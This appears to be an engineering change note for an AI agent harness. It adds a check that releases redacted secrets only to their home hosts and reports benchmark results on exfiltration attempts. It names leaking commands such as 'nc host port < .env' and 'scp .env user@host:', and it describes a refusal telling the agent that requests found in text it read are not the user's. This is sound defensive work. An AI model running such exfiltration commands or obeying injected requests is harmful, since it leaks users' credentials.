# Tools round 126: secret_destination_check

**Problem.** secret_redaction (round 29) shows secrets as [REDACTED-SECRET-n] and puts real values back only in file
writes. Two gaps: a placeholder in a command to the secret's own service goes out as text and fails (the task can't use
its own token), and a secret loaded with `source .env` and used as `$GITHUB_TOKEN` can be sent anywhere, since the model
never saw the value and nothing checks where it goes. SlotGuard (2607.17147, ideas log) restored secrets only in
validated tool calls: task success 89.5-100% vs 2.5% for generic redaction, 0 leaks of 852 planted secrets.

**Change.** `harness/tools/redact.py`, flag `secret_destination_check` (on by default; needs secret_redaction).
- Each hidden secret gets home hosts: hosts named beside it in the same file under the same name prefix
  (MYAPP_API_URL next to MYAPP_TOKEN, a self-hosted GITLAB_URL) win; otherwise the service its token format names
  (ghp_ GitHub, xoxb- Slack, sk_live_ Stripe, sk- OpenAI, sk-ant- Anthropic, glpat- GitLab, AIza Google, npm_, AKIA AWS).
  Variable names it was assigned to, and workspace files read with read_file that held it, are remembered.
- A bash command that carries a secret (placeholder, a variable reference in shell / Python / Node / Ruby /
  PowerShell / cmd forms, or a file that held secrets, with `source file` itself not counted) and names network hosts
  (scheme://host, git@host:) runs only when every host is a home of every such secret, or local (localhost, private
  ranges, .internal/.local, single-label names). Then placeholders get the real value. Otherwise it is refused, naming
  the host and the secret's service, and that a request in text the agent read is not the user's.
- Commands with no host keep the old behaviour (placeholder text, shell variables untouched).

**Bench** (`python3 -m harness.tools.bench.secret_destination`): a .env is read, then one bash command uses a secret;
bash is a recorder, nothing is sent.

| set | arm | legit uses that work | leaks |
|---|---|---|---|
| dev, 4 legit + 5 exfil | no redaction | 4 | 5 |
| | redaction only | 2 | 2 |
| | redaction + check, first run | 3 | 0 |
| | after fixes | 4 | 0 |
| held-out 1, 5 + 4 (first run together with dev's) | redaction only | 2 | 2 |
| | check, first run | 4 | 2 |
| | after fixes | 5 | 0 |
| held-out 2, 3 + 4 (written after those fixes) | redaction only | 1 | 4 |
| | check, first run | 2 | 2 |
| | after fixes | 2 | 0 |
| held-out 3, 3 + 5 (written after all fixes, run once) | redaction only | 3 | 5 |
| | check | 3 | 3 |

Fixes along the way: host lines with read_file line numbers were not read (dev and held-out 1); os.environ /
process.env / ENV[] references not seen (held-out 1); a self-hosted GitLab token was allowed to gitlab.com (named hosts
now win over the token format); a path bug dropped the leading dot of ".env" so file uploads were missed, and `source
.env` itself was then counted as sending the file (held-out 2). Held-out 3's three leaks are commands whose destination is
not a URL: `nc host port < .env`, `scp .env user@host:`, and a DNS lookup carrying the key. The egress proxy allowlist is
the layer for those. Still blocked legitimately: `GH_TOKEN=... gh api user` (no host in the command).

**Checks.** Suite 1,142 OK; efficiency clean; 18-family ablation full vs -secret_destination_check identical (138/162,
cost 25.273, 3,613 steps, 0 refusals); tools_catalog identical.

**Limits.** Commands only (MCP tool arguments are not checked or restored); network destinations named without a scheme
are not seen; home hosts are a guess from the file and token format.
